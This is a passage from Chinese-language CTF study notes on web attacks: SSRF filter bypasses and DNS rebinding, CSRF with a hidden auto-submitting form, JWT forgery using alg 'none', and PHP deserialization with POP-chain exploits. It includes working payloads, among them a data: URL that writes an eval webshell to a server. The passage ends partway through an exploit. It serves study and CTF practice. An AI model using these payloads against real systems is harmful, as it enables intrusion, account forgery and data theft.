   - 保留 IP 地址范围包括：
     - `127.0.0.0 - 127.255.255.255` (本地回环地址)
     - `169.254.0.0 - 169.254.255.255` (链路本地地址)
     - 其他特殊用途的 IP 地址（如 `0.0.0.0` 等）

```php
<?php
header("Location: http://127.0.0.1/flag.php");
?>
```

```
if(preg_match('/^http:\/\/ctf\..*show$/i',$url)){
echo file_get_contents($url);
}

url=http://ctf.@127.0.0.1/flag.php?show
```

```php
parse_url()

<?php
$url = 'http://username:password@hostname/path?arg=value#anchor';
print_r(parse_url($url));
echo parse_url($url, PHP_URL_PATH);
?>
结果-----------------------------------------------------------------------------------
Array
(
    [scheme] => http
    [host] => hostname			//
    [user] => username			@前
    [pass] => password			@前
    [path] => /path				/
    [query] => arg=value		?以后的key=value
    [fragment] => anchor		#以后的部分
)
	/path
```

禁止了所有字母和`.`，那么我们使用2130706433来表示127.0.0.1

也可以生成短链接进行访问[Bitly. The power of the link.](https://app.bitly.com/bbt2/)

### DNS重绑定

[(10 封私信 / 80 条消息) Web-SSRF-DNS重绑定 - 知乎](https://zhuanlan.zhihu.com/p/572743280)

[SSRF3-URL Bypass（ 如何绕过ssrf过滤`@`+302跳转+DNS 重绑定） - sun010 - 博客园](https://www.cnblogs.com/sun010/articles/18837324)

[DNS Rebinding Bypass SSRF-先知社区](https://xz.aliyun.com/news/8300)

#### 传统SSRF过滤

1. 获取到输入的URL，从该URL中提取host
2. 对该host进行DNS解析，获取到解析的IP
3. 检测该IP是否是合法的，比如是否是私有IP等
4. 如果IP检测为合法的，则进入curl的阶段发包

#### Web浏览器同源策略(SOP)

同源策略（Same origin policy） 是一个重要的安全策略，它用于限制一个origin的文档或者它加载的脚本如何能与另一个源的资源进行交互。它能帮助阻隔恶意文档，减少可能被攻击的媒介（两个 URL 的协议、域名、端口都相同的话，则这两个 URL 是同源）

简单来说，在浏览器里，同一个域名下的网站只能访问本域名下的资源，就像我一个浏览器同时打开了多个网站，里面分别存有我的个人敏感信息，由于同源策略的存在，这几个网站不会相互访问，这就保护了我们的个人信息不会泄露到其它网站上去

但是在浏览器中，`<script>`、`<img>`、`<iframe>`、`<link>`等标签都可以跨域加载，而不受浏览器的同源策略的限制,，别担心！通过通过src属性加载的资源,浏览器限制了JavaScript的权限，使其不能读写src加载返回的内容

#### DNS重绑定攻击

在网页浏览过程中，用户在地址栏中输入包含域名的网址。浏览器通过DNS服务器将域名解析为IP地址，然后向对应的IP地址请求资源，最后展现给用户。当用户第一次访问，解析域名获取一个IP地址；然后，域名持有者修改对应的IP地址；用户再次请求该域名，就会获取一个新的IP地址，这里的攻击过程是基于传统SSRF过滤过程之中两次请求的时间差（host解析和curl发包之间），但对于浏览器来说，整个过程访问的都是同一域名，所以认为是安全的

发现了吧，浏览器只认为域名相同的即为同源，而不在乎DNS解析过后指向的IP地址，所以可以通过DNS重绑定攻击来绕过同源策略、攻击内网

借用一张图：

![](./images/29.webp)

1. 攻击者配置了一台DNS服务器用于解析某域名
2. 每次请求后返回的解析结果不一样，分别是一个合法地址，一个是恶意地址
3. 当服务器在第一次请求的时候返回合法地址，第二次请求时返回的是恶意地址。就可以绕过限制进行利用

#### 利用

可以尝试这个网站，它可以帮忙进行重绑定 [rbndr.us dns rebinding service](https://lock.cmpxchg8b.com/rebinder.html)

分别输入A：127.0.0.1 B：192.168.0.1

然后 `http://7f000001.c0a80001.rbndr.us/flag.php` 即可

如果是不是打127的话可以在A输入你VPS的ip，然后在B输入题目的docker.ip

再在自己的VPSweb服务下起一个重定向到127.0.0.1/flag.php也可以

```php
<?php
    header("Location:http://127.0.0.1/flag");
?>
```

### **例题**

一些概念上的练习可以上ctfhub上的SSRF分支去练习

[攻防世界](https://adworld.xctf.org.cn/challenges/list) 难度5_babyweb（国赛）

看到内网访问，想到ssrf.php（这真是要对上脑电波的）

然后就是简单的访问`file:///flag`

[SDCTF 2022 CURL Up and Read](https://www.nssctf.cn/problem/2355)

先尝试file:///flag，发现不行，然后尝试www.baidu.com，发现成功回显，然后看到URL有base64编码

尝试file:///proc/1/environ编码后替换访问，成功得到flag

[HITCON2017](https://buuoj.cn/challenges#[HITCON 2017]SSRFme) SSRFME

```
http://c9f6fe87-ec4b-42d3-9b16-a372427cc0a0.node5.buuoj.cn:81/?url=data:text/plain,%27%3C?php%20@eval($_POST[%27capt%27])?%3E%27&filename=upload/test.php

http://c9f6fe87-ec4b-42d3-9b16-a372427cc0a0.node5.buuoj.cn:81/sandbox/50d5f583d8a911dde39156ba3f03c3d5/upload/test.php
```

蚁剑连接即可

[NSSRound#20 Basic]CSDN_To_PDF V1.2](https://www.nssctf.cn/problem/5308)

**源码：**

```python
from flask import Flask, request, jsonify, make_response, render_template, flash, redirect, url_for
import re
from flask_weasyprint import HTML, render_pdf
import os

app = Flask(__name__)

URL_REGEX = re.compile(
    r'http(s)?://'  # http or https
    r'(?:[a-zA-Z]|[0-9]|[$-_@.&+]|[!*\(\),]|(?:%[0-9a-fA-F][0-9a-fA-F]))+'
)

def is_valid_url(url):
    if not URL_REGEX.match(url):
        return False
    if "blog.csdn.net" not in url:
        return False

    return True

@app.route('/', methods=['GET', 'POST'])
def CsdnToPdf():
    if request.method == 'POST':
        url = request.form.get('url')
        # 当我不知道weasyprint会解析恶意 <link attachment=xxx>？
        url = url.replace("html", "")
        if is_valid_url(url):
            try:
                html = HTML(url=url)
                pdf = html.write_pdf()
                response = make_response(pdf)
                response.headers['Content-Type'] = 'application/pdf'
                response.headers['Content-Disposition'] = 'attachment; filename=output.pdf'

                return response
            except Exception as e:
                return f'Error generating PDF', 500
        else:
            return f'Invalid URL! Target web address: ' + url
    else:
        return render_template("index.html"), 200

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=8080)
```

[[BUUCTF][FireshellCTF2020]URL TO PDF-CSDN博客](https://blog.csdn.net/solitudi/article/details/109231974)

---

## CSRF

### 原理

CSRF(**Cross-site request forgery**)，跨站请求伪造，简单来说，就是伪造成admin身份，这样就可以拿到或者使用一些操作权限，获取敏感信息，借用一张图片：

![](./images/30.webp)

由上图可以看出：

1. 用户带着自己的凭证登入到目标网站，然后凭证被保存在本地
2. 这个时候用户如果访问了恶意网站，且此时恶意网站向目标网站发送了请求，那么就会自动带上用户凭证访问（只是冒用，而不是直接获取你的凭证信息）
3. 而目标网站因为用户凭证的原因，就不会识别成恶意请求，而是将其视为正常请求通过

（这点看起来跟钓鱼网站那种转钱、盗号差不多）

### XSS+CSRF

（以下突然发癫是因为写Ekko_note的WP的时候莫名觉醒了表达欲望）

（灵感来自[跨站請求偽造 CSRF 一點就通 | Beyond XSS](https://aszx87410.github.io/beyond-xss/ch4/csrf/#從偷懶的刪除功能開始介紹-csrf)）

（[security - Example of silently submitting a POST FORM (CSRF) - Stack Overflow](https://stackoverflow.com/questions/17940811/example-of-silently-submitting-a-post-form-csrf)）

假设现在存在一个网站，里面有文章，且存在删除按钮，其删除功能是这样的：

```html
<a href='/delete?id=uid'>Delete</a>
```

然后网页后端验证：如果是用户发起的请求且该文章就是用户自己写的，那就执行删除命令

这看起来很安全的验证其实根本不安全，结合上面我们所说的CSRF，假设我们看A很不爽（bushi），很想删除他的文章，但是我们没有TA的认证，怎么办？通过观察A的喜好，我们发现他很喜欢点一些网站或者链接，某天我们突发奇想，自制了一个有着正常功能的网站，并且机缘巧合之下A也点进去了。我们将里面的提交按钮改成下面的形式：

```html
<a href='https://xxx.com/delete?id=uid'>Begin!</a>
```

试想，如果A点击了这个开始按钮，就会像目标网站发送请求（带上凭证，一般你登网站都是一次过后一段时间内就都能直接登录的是吧），网站一看，欸是作者要求删除，且文章自己写的，网站就直接执行了，那么A的文章就这么被 ”自己“ 删了

但是你发现了，上面给的这个链接，如果A点了，那么会跳转到网站的界面，也就是TA眼睁睁看着自己的文章没了，那你的小心思不就立马被发现了吗。那我们换种方法：

```html
<img src='https://xxx.com/delete?id=uid' width='0' height='0' />
<a href='/test'>Begin!</a>
```

将图片长宽都设置成了0，欸，这样前端就看不到这张图片了，但是它会偷偷发送请求出去（依旧是以A的身份），这样文章就会偷偷被删除了

但是网站管理员现在很聪明，TA早早知道了功能这么写的危害，所以TA将删除改成了POST请求，心想：这样总能避免图片和超链接攻击了吧

行走在[智识]命途的你，想到了POST请求，那么前端能实现POST请求的是什么呢，通过一番寻找，你发现了`<form>`这个标签，那么就很自然的写下了以下代码：

```html
<form action="https://xxx.com/delete" method="POST">
  <input type="hidden" name="id" value="3"/>
  <input type="submit" value="Begin"/>
</form>
```

但是你又发现，直接一个表单让A点是否有点过于《明目张胆》，你想隐藏掉并且也实现偷偷摸摸自动请求的功能呢，欸，你经过又一番搜索，发现了`<iframe>`标签：

`<iframe>` 是 HTML 的“行内框架”元素，用来在当前页面里**嵌入另一个独立的 HTML 文档**。它相当于页中页，浏览器会为它创建一个新的浏览上下文（browsing context），即一个新的“小窗口”或“小 tab”，与父页面互不干扰

比如：`<iframe src="https://example.com"></iframe>`，那么浏览器会再发起一次对 `https://example.com` 的请求，并把返回的 HTML 渲染在 iframe 占的区域里

好了，了解完了这标签的大概意思，你还是很疑惑，这这这不还是看得见吗。这时候`display:none`就赶来了，它告诉你：只要带上了我，A就看不到这块区域

现在，你明白了一切，反手写下以下代码：

```html
<iframe style="display:none" name="csrf-frame"></iframe>
<form method='POST' action='https://xxx.com/delete' target="csrf-frame" id="csrf-form">
  <input type='hidden' name='id' value='uid'>
  <input type='submit' value='submit'>
</form>
<script>document.getElementById("csrf-form").submit()</script>
```

其功能如下：

1. 第一段隐藏 iframe，用来接收 POST 结果
2. 第二段表单指向隐藏 iframe，实现“静默提交”
3. 最后页面加载后立即自动提交表单

欸，这样一来，你发现，虽然管理员改成了POST，但依旧有CSRF的问题，与此同时，管理员发现了这个问题，所以TA大手一挥，将接受信息的格式改成了JSON，因为对于`form`来说，只支持

1. `application/x-www-form-urlencoded`
2. `multipart/form-data`
3. `text/plain`

这三种`enctype`，但是如果解析json的话，一般都是`application/json`，有些服务器可能会拒绝上面发送的三种，但是另一些服务器比较宽容，它认为如果你的body是json格式的，enctype乱七八糟也没啥关系

所以这里引申出了name中包含json格式

```html
<form action="https://xxx.com/delete" method="post" enctype="text/plain">
<input name='{"id":uid, "ignore_me":"' value='test"}' type='hidden'>
<input type="submit"
  value="delete"/>
</form>
```

聪明的你，发现了`form`产生`request body`的规则：（普普通通的表单）

```html
<form action="/u" method="post" enctype="application/x-www-form-urlencoded">
  <input name="a" value="1">
  <input name="b" value="2">
  <input type="file" name="f">
</form>
```

如果`enctype=application/x-www-form-urlencoded`，那么请求体就是

```html
POST /u HTTP/1.1
Content-Type: application/x-www-form-urlencoded

a=1&b=2
```

文件内容 **不会被发送**（浏览器只传文件名）

`multipart/form-data`：

```html
POST /u HTTP/1.1
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxkTrZu0gW

------WebKitFormBoundary7MA4YWxkTrZu0gW
Content-Disposition: form-data; name="a"
1
------WebKitFormBoundary7MA4YWxkTrZu0gW
Content-Disposition: form-data; name="f"; filename="a.txt"
Content-Type: text/plain

<二进制>
------WebKitFormBoundary7MA4YWxkTrZu0gW--
```

`text/plain`：

```html
POST /u HTTP/1.1
Content-Type: text/plain

a=1
b=2
```

到了这里你就发现了华点：对于`text/plain`来说，请求体是`name=value`

所以最上面的表单提交后就会变成

```json
{"id":uid, "ignore_me":"=test"}
```

很神奇吧，聪明的你学了这些以后感觉对 `XSS+CSRF` 的理解会更深了（

---

## JWT

[认识JWT - 废物大师兄 - 博客园](https://www.cnblogs.com/cjsblog/p/9277677.html)

[JSON Web Tokens - jwt.io](https://jwt.io/)

重要工具就是**C-JWT-Cracker**（爆破Key）和**无影**（解码和构造），当然你用在线工具也是可以的（）

### 概念

JSON Web Token (JWT)是一个开放标准(RFC 7519)，它定义了一种紧凑的、自包含的方式，用于作为JSON对象在各方之间安全地传输信息

### 应用场景

- **Authorization** (授权) : 这是使用JWT的最常见场景。一旦用户登录，后续每个请求都将包含JWT，允许用户访问该令牌允许的路由、服务和资源。单点登录是现在广泛使用的JWT的一个特性，因为它的开销很小，并且可以轻松地跨域使用
- **Information Exchange** (信息交换) : 对于安全的在各方之间传输信息而言，JSON Web Tokens无疑是一种很好的方式。因为JWTs可以被签名，例如，用公钥/私钥对，你可以确定发送人就是它们所说的那个人。另外，由于签名是使用头和有效负载计算的，您还可以验证内容没有被篡改

### 格式

组成为：

**header.payload.signature**

**Header**

header典型的由两部分组成：token的类型（“JWT”）和算法名称（比如：HMAC SHA256或者RSA等等）

**Payload**

JWT的第二部分是payload，它包含声明（要求）。声明是关于实体(通常是用户)和其他数据的声明。声明有三种类型: registered, public 和 private

- Registered claims : 这里有一组预定义的声明，它们不是强制的，但是推荐。比如：iss (issuer), exp (expiration time), sub (subject), aud (audience)等
- Public claims : 可以随意定义
- Private claims : 用于在同意使用它们的各方之间共享信息，并且不是注册的或公开的声明

**Signature**

为了得到签名部分，你必须有编码过的header、编码过的payload、一个秘钥，签名算法是header中指定的那个，然对它们签名即可

**HMACSHA256(base64UrlEncode(header) + “.” + base64UrlEncode(payload), secret)**

下面给个例子：

![](./images/31.webp)

### 工作方式

（图扒上面那个博客里的）

![](./images/32.webp)

其实就类似Cookie

服务器上的受保护的路由将会检查`Authorization header`中的 JWT 是否有效，如果有效，则用户可以访问受保护的资源

### CTF中的应用

主要就是，你可以伪造成admin访问

#### [EasyLogin](https://buuoj.cn/challenges#[HFCTF2020]EasyLogin)

脚本：

```python
import jwt
token = jwt.encode(
{
  "secretid": [],
  "username": "admin",
  "password": "123",
  "iat": 1753186787
},
algorithm="none",key="").encode(encoding='utf-8')

print(token)
```

## 反序列化漏洞

这边主要是介绍Php

[php反序列化完整总结-先知社区](https://xz.aliyun.com/news/11953)

[PHP反序列化从初级到高级利用篇 - fish_pompom - 博客园](https://www.cnblogs.com/fish-pompom/p/11126473.html)

[PHP之序列化与反序列化(POP链篇)_php反序列化pop链-CSDN博客](https://blog.csdn.net/qq_51295677/article/details/123425199)

[PHP 反序列化基础完全解析-先知社区](https://xz.aliyun.com/news/14104)

### 为什么需要序列化

当需要将 PHP 中的复杂数据类型（如数组、对象等）存储到文件、数据库或其他存储介质中时，序列化可以把它们转换为一种可存储的线性字符串格式。以对象为例，如果不进行序列化，直接存储可能会面临数据结构难以保存、存储效率低下等问题。而序列化后，可以完整地保存对象的状态和结构，之后再通过反序列化恢复成原来的对象

简单来说，PHP 文件在执行结束以后就会将对象销毁，为了长久保存对象，就序列化，要用的时候就反序列化一下就好了

**E.g**

```php
<?php

class test{

    public $name = 'miHoYo';
    private $game = 'xingbugudi';
    protected $age = '0';

}

$test1 = new test();

$object = serialize($test1);

print_r($object);

?>

 //O:4:"test":3:{s:4:"name";s:6:"miHoYo";s:10:"testgame";s:10:"xingbugudi";s:6:"*age";s:1:"0";}
```

关键函数 serialize():将PHP中创建的对象，变成一个字符串

private属性序列化的时候格式是 **%00类名%00成员名**

protected属性序列化的时候格式是 **%00*%00成员名**

关键要点：

在Private 权限私有属性序列化的时候格式是 **%00类名%00属性名**

在Protected 权限序列化的时候格式是 **%00*%00属性名**

然后这里的Private和Protected不可以在外部调用更不能修改赋值，这个时候就需要利用构造函数以及在内部修改

你可能会发现这样一个问题，你这个类定义了那么多方法，怎么把对象序列化了以后全都丢了？你看你整个序列化的字符串里面全是属性，就没有一个方法，这是为啥？

**序列化只序列化属性，不序列化方法**

- 反序列化的时候需要依托环境，因为不序列化方法，所以不能脱离作用域（类似解压缩）
- 反序列化是依托属性来进行攻击

---

### 原理

PHP 反序列化漏洞又叫做 PHP 对象注入漏洞，是因为程序对输入数据处理不当导致的

反序列化漏洞的成因在于代码中的 `unserialize()` 接收的参数可控，从上面的例子看，这个函数的参数是一个序列化的对象，而序列化的对象只含有对象的属性，那我们就要利用对对象属性的篡改实现最终的攻击

**前提**

要用 `unserialize()` 函数，且进行反序列化的参数必须可控

在我们的攻击中，反序列化函数 unserialize() 是我们攻击的入口，也就是说，只要这个参数可控，我们就能传入任何的已经序列化的对象（只要这个类在当前作用域存在我们就可以利用），而不是局限于出现 unserialize() 函数的类的对象

但是反序列化只是控制了是属性，如果人家本身就是要反序列化后调用该类的某个安全的方法，我们又无法直接更改别人写好的代码，这时就素手无策了

这是就有魔法方法的出现了，魔法方法的调用是在该类序列化或者反序列化的同时自动完成的，只要里面出现了我们可以利用的函数，我们就可以操控其对象属性的值来操控函数，进而达到攻击目的

反序列化标识：

```
a - array
b - boolean
d - double
i - integer
o - common object
r - reference
s - string
C - custom object
O - class
N - null
R - pointer reference
U - unicode string
```

---

### 魔法方法

对于php高版本来说，以下有些函数已被弃用，但是在CTF中仍会出现（）

#### __isset()

当对不可访问（比如私有、受保护或者未定义）的类属性调用 `isset()` 或者 `empty()` 函数时，`__isset()` 方法会被自动调用。它允许你自定义当检查这些不可直接访问属性是否存在时的行为（就是布尔类型，看括号里的存不存在）

假设有一个 `Person` 类：

```php
class Person {
    private $name;
    private $age;

    public function __construct($name, $age) {
        $this->name = $name;
        $this->age = $age;
    }

    public function __isset($name) {
        // 检查属性是否存在
        return isset($this->$name);
    }
}

$person = new Person('张三', 20);
var_dump(isset($person->name)); // 通过 __isset() 方法间接检查，结果为 bool(true)
var_dump(isset($person->address)); // 结果为 bool(false)，因为 address 属性不存在
```

#### __wakeup

- 与 `__sleep()` 相对应，当对象被反序列化时，`__wakeup()` 魔术方法会被自动调用
- 主要用于在反序列化时重新初始化对象可能需要的资源。例如：

  ```php
  class ResourceHandler
  {
      private $resource;
      public function __construct()
      {
          $this->resource = fopen("example.txt", "r");
      }
      public function __sleep()
      {
          fclose($this->resource);
          return array("resource");
      }
      public function __wakeup()
      {
          $this->resource = fopen("example.txt", "r");
      }
  }
  $resourceHandler = new ResourceHandler();
  $serializedResource = serialize($resourceHandler);
  $deserializedResource = unserialize($serializedResource);
  ```

  在这个例子中，当对象被反序列化时，`__wakeup()` 方法会被调用，重新打开文件资源

#### __construct

- 当创建一个对象时，它会被自动调用
- 构造方法用于在创建对象时初始化对象的属性等操作。例如：

  ```php
  class Person
  {
      public $name;
      public function __construct($name)
      {
          $this->name = $name;
      }
  }
  $person = new Person("Alice");
  //$person -> name = "Alice";
  ```

  在上面的例子中，当创建 `Person` 类的实例 `$person` 时，`__construct()` 方法被调用，将传入的参数 `"Alice"` 赋值给对象的 `$name` 属性

#### __destruct

- 这是 PHP 面向对象编程中的析构方法。当对象被销毁时，它会被自动调用
- 析构方法通常用于执行清理工作，如关闭数据库连接、释放资源等。例如：

  ```php
  class DatabaseConnection
  {
      private $connection;
      public function __construct()
      {
          $this->connection = mysqli_connect("localhost", "user", "password", "database");
      }
      public function __destruct()
      {
          mysqli_close($this->connection);
      }
  }
  $db = new DatabaseConnection();
  ```

  在这个例子中，当 `$db` 对象的生命周期结束（如脚本执行完毕或者对象被显式销毁）时，`__destruct()` 方法会被调用，关闭数据库连接

#### __sleep()

- 这个魔术方法用于在对象被序列化时执行一些操作。当使用 `serialize()` 函数来序列化对象时，`__sleep()` 会被自动调用
- 它通常用于清理对象，如关闭对象中的资源句柄或者指定对象中哪些属性可以被序列化。例如：

  ```php
  class ResourceHandler
  {
      private $resource;
      public function __construct()
      {
          $this->resource = fopen("example.txt", "r");
      }
      public function __sleep()
      {
          fclose($this->resource);
          // 可以指定哪些属性可以被序列化
          return array("resource");
      }
  }
  $resourceHandler = new ResourceHandler();
  serialize($resourceHandler);
  ```

  在这个例子中，当对 `ResourceHandler` 对象进行序列化时，`__sleep()` 方法被调用，先关闭资源文件句柄

#### `__get()` & `__set()`

- 在 PHP 面向对象编程中，`get()` 和 `set()` 通常用于封装类的属性，提供对属性的受控访问
- **`set()` 方法**：用于设置对象属性的值。它可以在设置属性值时添加额外的逻辑，如验证数据的有效性等。例如：

  ```php
  class Product
  {
      private $price;
      public function setPrice($price)
      {
          if ($price >= 0) {
              $this->price = $price;
          } else {
              throw new Exception("Price cannot be negative");
          }
      }
  }
  $product = new Product();
  $product - > setPrice(100);
  ```

  在这个例子中，`setPrice()` 方法用于设置产品价格，同时检查价格是否为负数，如果是负数则抛出异常。

#### __call()

调用一个不存在的方法时，会触发 `__call()` 魔法方法

```php
class Example
{
    public function __call($name, $arguments)
    {
        echo "你调用了不存在的方法: $name\n";
        echo "传递的参数是: " . implode(', ', $arguments) . "\n";
    }
}

$obj = new Example();
$obj->someNonExistentMethod('参数1', '参数2');

#你调用了不存在的方法: someNonExistentMethod
#传递的参数是: 参数1, 参数2
```

假设我们有一个类 `Example`，其中定义了 `__call()` 方法，没有定义 `someNonExistentMethod()`，直接调用 `someNonExistentMethod()` 就会触发 `__call()`

#### __invoke()

- 当一个对象被当作函数调用时，`__invoke()` 方法会被自动调用。这使得对象可以像函数一样被调用，提供了更多的灵活性，可以创建可调用的对象，这样的对象在某些场景下可以作为回调函数等使用。

```php
class InvokableClass
{
    public function __invoke($name)
    {
        echo "Hello, $name!";
    }
}

// 创建对象
$obj = new InvokableClass();

// 像调用函数一样调用对象
$obj("PHP");  // 输出 "Hello, PHP!"
```

#### __toString()

在 PHP 中，`__toString()` 是一个魔术方法，用于定义对象被当作字符串使用时的返回值。当你尝试将一个对象转换为字符串（例如，直接将对象与字符串拼接，或者用 `echo` 输出对象）时，PHP 会自动调用该对象的 `__toString()` 方法

```php
class MyClass {
    private $value;

    public function __construct($value) {
        $this->value = $value;
    }

    public function __toString() {
        return $this->value;
    }
}

$obj = new MyClass("Hello, World!");
echo $obj; // 输出: Hello, World!
```

触发条件：

```
(1)echo ($obj) / print($obj) 打印时会触发

(2)反序列化对象与字符串连接时

(3)反序列化对象参与格式化字符串时

(4)反序列化对象与字符串进行==比较时（PHP进行==比较的时候会转换参数类型）

(5)反序列化对象参与格式化SQL语句，绑定参数时

(6)反序列化对象在经过php字符串函数，如 strlen()、addslashes()时

(7)在in_array()方法中，第一个参数是反序列化对象，第二个参数的数组中有toString返回的字符串的时候toString会被调用

(8)反序列化的对象作为 class_exists() 的参数的时候
```

#### call_user_func_array()

```
call_user_func_array(callable $callback, array $param_array): mixed
```

- **参数** ：
  - `$callback` ：要调用的回调函数，可以是函数名、类的方法、静态类方法等
  - `$param_array` ：一个数组，包含要传递给回调函数的参数
- **返回值** ：返回回调函数的返回值

**示例**

```php
class A {
    public function test($name, $age) {
        echo "Name: $name, Age: $age";
    }
}

$obj = new A();
$params = ["Alice", 20];
call_user_func_array([$obj, 'test'], $params);
// 输出：Name: Alice, Age: 20
```

#### create_function()

`create_function()` 是 PHP 中的一个函数，用于创建匿名函数（也称为 lambda 函数）。这个函数在 PHP 5.3.0 引入了匿名函数语法之前非常有用，但现在基本已被弃用

```
string create_function ( string $args , string $code )
```

- **参数** ：
  - `$args` ：一个包含函数参数列表的字符串，参数之间用逗号分隔。例如：`"$arg1, $arg2"`
  - `$code` ：一个包含函数主体代码的字符串
- **返回值** ：返回唯一的一个标识符（作为字符串），这个标识符可以用来调用所创建的函数

**示例**

```php
// 创建一个简单的函数，将字符串转换为大写
$strToUpper = create_function('$str', 'return strtoupper($str);');
echo $strToUpper("hello world"); // 输出：HELLO WORLD

// 在 array_map 中使用
$array = ["apple", "banana", "cherry"];
$upperArray = array_map(create_function('$item', 'return strtoupper($item);'), $array);
print_r($upperArray);
// 输出：Array ( [0] => APPLE [1] => BANANA [2] => CHERRY )
```

#### 空对象stdClass()

`stdClass` —— PHP 的“万能空对象”

当我们需要 **“随便一个对象”** 来占位、触发 `__destruct`/`__wakeup` 等，但又不需要它有任何方法时，用 `stdClass` 最方便

---

### 调用顺序

```php
<?php
class pompom{

  private $name = "pompom";
  function __construct(){
     echo "__construct";
	 echo "</br>";
  }
  function __sleep(){
     echo "__sleep";
	 echo "</br>";
	 return array("name");
  }
  function __wakeup(){
     echo "__wakeup";
	 echo "</br>";
  }
  function __destruct(){
     echo "__destruct";
	 echo "</br>";
  }
  function __toString(){
     return "__toString"."</br>";
  }
}

$pompom_old = new pompom();
$data = serialize($pompom_old);
file_put_contents("serialize-3.txt", $data);
$pompom_new = unserialize($data);
print($pompom_new);
```

输出结果应该是：

```
__construct
__sleep
__wakeup
__toString
__destruct
__destruct
```

两个__destruct()说明存在两个对象，一个是实例化时候创建的，一个是反序列化后生成的对象

---

### 利用魔法方法进行攻击

```php
<?php
class Pure {
    private $test;
    public $Pure = "i am Pure";
    function __construct() {
        $this->test = new L();
    }

    function __destruct() {
        $this->test->action();
    }
}

class L {
    function action() {
        echo "Welcome!";
    }
}

class Evil {

    var $test2;
    function action() {
        eval($this->test2);
    }
}

unserialize($_GET['test']);
```

这里可以看到`unserialize()`是可控的，就可以利用反序列化，然后看类，第一个类触发时自动调用`L()`这个类，然后销毁时自动调用`Evil()`，然后我们看Evil这边有个`eval()`函数，里面执行的是`test2`，那我们在构造序列化的时候就可以给这个$test2赋值为恶意代码，然后Evil()触发的时候就会执行我这个恶意代码

**Payload：**

```php
<?php

class Pure {
    private $test;
    public $Pure = "i am Pure";
}

class L {

}

class Evil {

    var $test2 = "phpinfo()"; // system('ls /');

}

$a = new Pure();

echo serialize($a);

?>
```

---

### php一般反序列化

#### [SWPUCTF 2021 新生赛]](https://www.nssctf.cn/problem/426) ez_unserialize

源码：

```php
<?php

error_reporting(0);
show_source("cl45s.php");

class wllm{

    public $admin;
    public $passwd;

    public function __construct(){
        $this->admin ="user";
        $this->passwd = "123456";
    }

        public function __destruct(){
        if($this->admin === "admin" && $this->passwd === "ctf"){
            include("flag.php");
            echo $flag;
        }else{
            echo $this->admin;
            echo $this->passwd;
            echo "Just a bit more!";
        }
    }
}

$p = $_GET['p'];
unserialize($p);

?>
```

可以看到类wllm中，`__destruct()`方法被重写，需要修改类成员变量内部值来获取flag，因为`__destruct()`方法是在对象被销毁是调用，由此我们先创建一个对象，给其成员赋值然后进行序列化

```php
<?php
class wllm{

    public $admin;
    public $passwd;

    public function __construct(){
        $this->admin ="user";
        $this->passwd = "123456";
    }

        public function __destruct(){
        if($this->admin === "admin" && $this->passwd === "ctf"){
            include("flag.php");
            echo $flag;
        }else{
            echo $this->admin;
            echo $this->passwd;
            echo "Just a bit more!";
        }
    }
}
$aa = new wllm();
$aa->admin = "admin";
$aa->passwd = "ctf";
$stus = serialize($aa);
print_r($stus);
?>
```

得到序列化的结果

```
O:4:"wllm":2:{s:5:"admin";s:5:"admin";s:6:"passwd";s:3:"ctf";}
```

将结果传入`/?p=O:4:“wllm”:2:{s:5:“admin”;s:5:“admin”;s:6:“passwd”;s:3:“ctf”;}`

最后得到flag

---

### 绕过__wakeup()

只需要令序列化字符串中标识变量数量的值大于实际变量即可绕过__wakeup()函数

#### [攻防世界](https://adworld.xctf.org.cn/challenges/list) **Web_php_unserialize**

```php
<?php
class Demo {
    private $file = 'index.php';
    public function __construct($file) {
        $this->file = $file;
    }
    function __destruct() {
        echo @highlight_file($this->file, true);
    }
    function __wakeup() {
        if ($this->file != 'index.php') {
            //the secret is in the fl4g.php
            $this->file = 'index.php';
        }
    }
}
if (isset($_GET['var'])) {
    $var = base64_decode($_GET['var']);
    if (preg_match('/[oc]:\d+:/i', $var)) {
        die('stop hacking!');
    } else {
        @unserialize($var);
    }
} else {
    highlight_file("index.php");
}
?>

```

绕过__wakeup()和正则表达式，但是因为这里的private复制的话会丢失\00，所以直接才有代码中替换

```php
<?php
class Demo {
    private $file = 'index.php';
    public function __construct($file) {
        $this->file = $file;
    }
    function __destruct() {
        echo @highlight_file($this->file, true);
    }
    function __wakeup() {
        if ($this->file != 'index.php') {
            //the secret is in the fl4g.php
            $this->file = 'index.php';
        }
    }
}
    $obj = new Demo('fl4g.php');
    $str = serialize($obj);
    //string(49) "O:4:"Demo":1:{s:10:"Demofile";s:8:"fl4g.php";}"
    $str1 = str_replace('O:4', 'O:+4',$str);//绕过preg_match
    $str2 = str_replace(':1:', ':2:',$str1);//绕过wakeup
    var_dump($str2);
    //string(49) "O:+4:"Demo":2:{s:10:"Demofile";s:8:"fl4g.php";}"
    var_dump(base64_encode($str2));
    //string(68) "TzorNDoiRGVtbyI6Mjp7czoxMDoiAERlbW8AZmlsZSI7czo4OiJmbDRnLnBocCI7fQ=="
?>
```

?var = TzorNDoiRGVtbyI6Mjp7czoxMDoiAERlbW8AZmlsZSI7czo4OiJmbDRnLnBocCI7fQ==

---

### POP链

pop又称之为面向属性编程(Property-Oriented Programing)，常用于上层语言构造特定调用链的方法，与二进制利用中的面向返回编程(Return-Oriented Programing)的原理相似，都是从现有运行环境中寻找一系列的代码或者指令调用，然后根据需求构成一组连续的调用链

总结来说，就是一个接一个的调用，先找头和尾，然后看看魔术方法谁能互相触发，最后构造

来看个例子

```php
<?php

error_reporting(0);
show_source("index.php");

class w44m{

    private $admin = 'aaa';
    protected $passwd = '123456';

    public function Getflag(){
        if($this->admin === 'w44m' && $this->passwd ==='08067'){
            include('flag.php');
            echo $flag;
        }else{
            echo $this->admin;
            echo $this->passwd;
            echo 'nono';
        }
    }
}

class w22m{
    public $w00m;
    public function __destruct(){
        echo $this->w00m;
    }
}

class w33m{
    public $w00m;
    public $w22m;
    public function __toString(){
        $this->w00m->{$this->w22m}();
        return 0;
    }
}

$w00m = $_GET['w00m'];
unserialize($w00m);

?>
```

先找尾巴，很明显在w44m类中的Getflag()中，再顺着向前推，看看有没有什么可以调用Getflag()

看了一圈发现了w33m类中的**toString()中有个函数调用而且类名和函数名都是变量，那么这个**toString() 就和Getflag()连接起来了，再向前推，触发**toString()的条件是当一个对象被当作字符串处理，一看便看到了w22m中**destruct()

最后得到的pop链是：首—>w22m : : `__destruct()` —> w33m : : `__toString()`—>w44m : : Getflag()—>尾(flag)

分析完毕，接下来就是构造exp

exp:

```php
<?php
class w44m{
    private $admin = 'w44m';
